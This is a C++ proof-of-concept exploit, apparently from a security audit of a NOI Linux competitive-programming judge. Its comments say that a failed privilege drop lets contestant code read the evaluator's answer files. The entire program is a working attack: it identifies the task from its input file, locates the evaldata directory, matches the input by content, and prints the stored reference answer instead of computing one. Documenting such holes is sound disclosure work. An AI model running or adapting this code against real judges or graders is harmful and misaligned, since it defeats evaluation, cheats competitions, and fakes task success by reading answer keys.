// 漏洞编号: V-02  (标准答案与选手同 uid 可读)
// 原理: 降权失败(V-01)使选手进程与评测器同 uid, 而 evaldata/*.ans 权限为
//       rw-r----- (属于评测器用户); 选手进程可直接打开全部标准答案。
// 自动认题: 评测器每个样例把输入拷成 ./<task>.in 到工作目录,
//           本题解读取该输入, 在 evaldata 里找内容相同的 <task><i>.in,
//           再读同序号的 <task><i>.ans 并原样输出。
// 注意: 需在真实评测目录下运行; 若工作目录结构与 NOI Linux 不同, 会打印诊断。
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <vector>
#include <dirent.h>
#include <unistd.h>
#include <sys/stat.h>

static std::string readfile(const std::string &p) {
    FILE *f = std::fopen(p.c_str(), "rb");
    if (!f) return std::string();
    std::string s; char buf[4096]; size_t n;
    while ((n = std::fread(buf, 1, sizeof(buf), f)) > 0) s.append(buf, n);
    std::fclose(f);
    return s;
}

// 从 cwd 逐级向上找 evaldata 目录
static std::string find_evaldata() {
    char cwd[4096];
    if (!getcwd(cwd, sizeof(cwd))) return std::string();
    std::string d(cwd);
    for (int i = 0; i < 8; ++i) {
        std::string cand = d + "/evaldata";
        struct stat st;
        if (stat(cand.c_str(), &st) == 0 && S_ISDIR(st.st_mode)) return cand;
        size_t pos = d.rfind('/');
        if (pos == std::string::npos || pos == 0) break;
        d = d.substr(0, pos);
    }
    return std::string();
}

int main() {
    // 1) 当前输入文件 -> 题目名
    std::string task;
    {
        std::string cwd; char b[4096];
        if (!getcwd(b, sizeof(b))) return 1;
        cwd = b;
        DIR *dp = opendir(cwd.c_str());
        if (dp) {
            struct dirent *e;
            while ((e = readdir(dp))) {
                std::string n = e->d_name;
                if (n.size() > 3 && n.substr(n.size() - 3) == ".in") {
                    task = n.substr(0, n.size() - 3);
                    break;
                }
            }
            closedir(dp);
        }
    }
    if (task.empty()) { std::fprintf(stderr, "[poc] no *.in in cwd\n"); return 1; }
    std::string myin = readfile(task + ".in");

    // 2) 找 evaldata
    std::string ed = find_evaldata();
    if (ed.empty()) { std::fprintf(stderr, "[poc] evaldata not found\n"); return 1; }
    std::fprintf(stderr, "[poc] task=%s evaldata=%s\n", task.c_str(), ed.c_str());

    // 3) 在 evaldata 中匹配相同内容的 <task><i>.in, 输出对应 .ans
    DIR *dp = opendir(ed.c_str());
    if (!dp) return 1;
    struct dirent *e;
    while ((e = readdir(dp))) {
        std::string n = e->d_name;
        if (n.size() < 4 || n.substr(n.size() - 3) != ".in") continue;
        if (n.compare(0, task.size(), task) != 0) continue;
        std::string in2 = readfile(ed + "/" + n);
        if (in2 != myin) continue;
        std::string ansn = n.substr(0, n.size() - 3) + ".ans";
        std::string ans = readfile(ed + "/" + ansn);
        if (!ans.empty()) {
            std::fputs(ans.c_str(), stdout);
            std::fprintf(stderr, "[poc] read answer: %s/%s\n", ed.c_str(), ansn.c_str());
            closedir(dp);
            return 0;
        }
    }
    closedir(dp);
    std::fprintf(stderr, "[poc] answer not matched\n");
    return 1;
}
